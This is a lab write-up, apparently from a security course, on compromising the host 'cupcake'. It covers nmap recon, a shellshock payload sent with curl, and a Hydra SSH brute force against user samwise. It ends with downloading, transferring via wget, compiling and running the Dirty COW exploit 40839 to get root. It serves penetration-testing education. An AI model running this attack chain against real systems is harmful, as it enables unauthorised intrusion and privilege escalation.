# cupcake.shire.local

The goal of this lab is to exploit a system known as "cupcake" on the shire.local network.

The end goal is to achieve elevated privileges on the cupcake system from a system that is on the same network. The steps to accomplish this are as follows:
1. Perform Recon on the machine to determine OS information and running services.
2. Research and find potential vulnerabilities based on my recon. Vuln's based on versions of running services and OS of system. 
3. Exploit the system using chosen vulnerabilities to gain basic user access.
4. Elevate to root.

## Recon
We will start with the most basic information we can find about the machine. We will run a quick nmap "-sV" scan to gather some service information. `-sV` tells nmap that I want it to specifically look for the services in use and the versions associated with them. Below is what I found from this scan on the target:

![image](https://user-images.githubusercontent.com/43732437/155238580-6a7bea35-1b3c-4180-a57c-8115fa4ac8e9.png)

As can be seen, we now know that the target is running OpenSSH 5.3 and Apache HTTPd 2.2.15. Since we know that the system is running an httpd server, we can navigate to the targets IP at `http://10.0.5.23` to see if we are able to access the content. Below are the results of this. 

![image](https://user-images.githubusercontent.com/43732437/155238819-d4bda2b5-9edc-4947-8f9a-7994ebf27bc7.png)

## Vulnerability Research
Jackpot! Based on the version of Apache that is running on this system is vulnerable to a vulnerability called shellshock, which allows for remote code injection through http. We are going to run an initial test to see if the HTTPD server will respond to code that we send it. I'll be using the command below to test: 

`nmap -sV -p 80 --script http-shellshock --script-args uri/cgi-bin/status,cmd="echo ; echo ; /usr/bin/whoami" 10.0.5.23`

The results of the command are below:

![image](https://user-images.githubusercontent.com/43732437/155240336-48d881be-65b6-48cb-b191-2c80e4870ad7.png)

Based on what the server has returned, we have indeed confirmed that this httpd server is susceptible to the shellshock vulnerability. This is great news because it creates a relatively simple avenue to gather more intimate information about this machine. Essentially, we can gather this information without ever leaving my home machine(no sustained connection to target machine required, only http requests).

Before we exploit shellshock, we're going to collect some additional information from the server. Below is the command used to retrieve the server's ifconfig information.

`curl -A'() {;:}; echo "Content-Type: text/plain"; echo; /sbin/ifconfig`

Results returned from this command: 

![image](https://user-images.githubusercontent.com/43732437/155242010-718927bf-f8a8-4c44-b133-bbac4888025b.png)

So, from here we can run pretty much any command we want that does not require elevated privileges since we have not gained that yet. The first thing I'll be asking the server for is the contents of the /etc/passwd directory. This is the most important part of the getting into the target system because it will tell us the users that we may be able to exploit. The command I'll be using to gather this information through an http request is below:

![image](https://user-images.githubusercontent.com/43732437/155240985-a94504ce-9284-42e7-8bb3-a2bd887a7616.png)

Most of the entries that were returned from the target don't look very promising, until you spot a user named **samwise** which sounds very likely to be a human user just based on the name and associated path and permissions. 

## Exploitation of Samwise
Now that we have a targeted user, we need to build a password list to crack the user's password. As a start, we'll sort through the rockyou.txt password list that comes included with Kali. My goal is to find all of the passwords in the list that have "samwise" it them in some form. In order to sort through this extremely large list I'll be using grep to quick find them. The command I used to find is below:

`sudo grep -i "samwise" /usr/share/wordlists/rockyou.txt > ~/Desktop/rocksamwise.txt`

After running this command, a list of 28 entries is spit out. 

### Rocking Samwise 
To attempt to crack samwise's password, we'll be using Hydra to check the passwords until we find the right one. The command I'll be using with hydra is below:

`hydra -l samwise -P ~/Desktop/rocksamwise.txt 10.0.5.23 -t 4 ssh`

![image](https://user-images.githubusercontent.com/43732437/155242257-2f37d38e-bcb0-4996-b654-df25dcf77cca.png)

Success! Hydra was able to find the correct password for the samwise account in the password list I created. Now, we can access the system via SSH because we know that SSH is running on the target system because of our recon earlier.

![image](https://user-images.githubusercontent.com/43732437/155614059-1776c204-6947-4375-b39c-7e7a8c179f53.png)

We've successfully accessed the target system with a valid account. The only thing left to do is elevate ourselves to have root privileges.

### Final Step: Elevate to Root
For this step, we will again have to find a vulnerability to gain root access. To do this, we'll be searching for a vulnerability on Exploit DB according to the version of linux that is running on the target machine. First, I'm going to search the Exploit DB files to find a vulnerability for the appropriate version of Linux (Kernel 2.6). We are greeted with a long list of matching vulnerabilities, but I am going to focus in on one in particular:

![image](https://user-images.githubusercontent.com/43732437/155614708-6a1f8b0b-4a62-4122-b134-7073441386fb.png)

Now that I've identified the vulnerability I'd like to use I'm going to pull down the code to my system:

`searchsploit -m 40839`

After this I will have a file called "40839.c". The next task is to get this file onto the target's system, which shouldn't be a challenge since we have access. I'm going to start a simple Python HTTP server on my home system that the file can be pulled from on the target.

`python3 -m http.server 8087`

This command starts the server on port 8087. Next, on the target system I'm going to use wget to pull down 40839.c from my the server. 

`wget http://10.0.99.113:8087/40839.c`

This will pull the file down onto the targets computer. The last step before we can execute the file is to compile it on the target system. I used this command to compile:

`gcc 40839.c -o dirtycow -lpthread -lcrypt`

The purpose of the "-lpthread" and "-lcrypt" is to ensure that packages needed for the executable to run are present. If we tried to compile without these options there would be errors and the program would not compile. Now that this is complete, we are left with an executable file called "dirtycow." 

Finally, we will run the file using `./dirtycow`. After running, we will be asked to set a new password for the root user that the script is going to create. After entering the password of your choosing, there will be a wait of around 2 minutes for it to finish running. 

When completed, the first step to check if the script was successful is checking the /etc/passwd file to see if a new user was created. With this particular script, the new user should be called "firefart". Once this has been confirmed, use the command `su - firefart` to login to the new account. You will be prompted to enter the password you chose and once logged in you will have root access to the system.





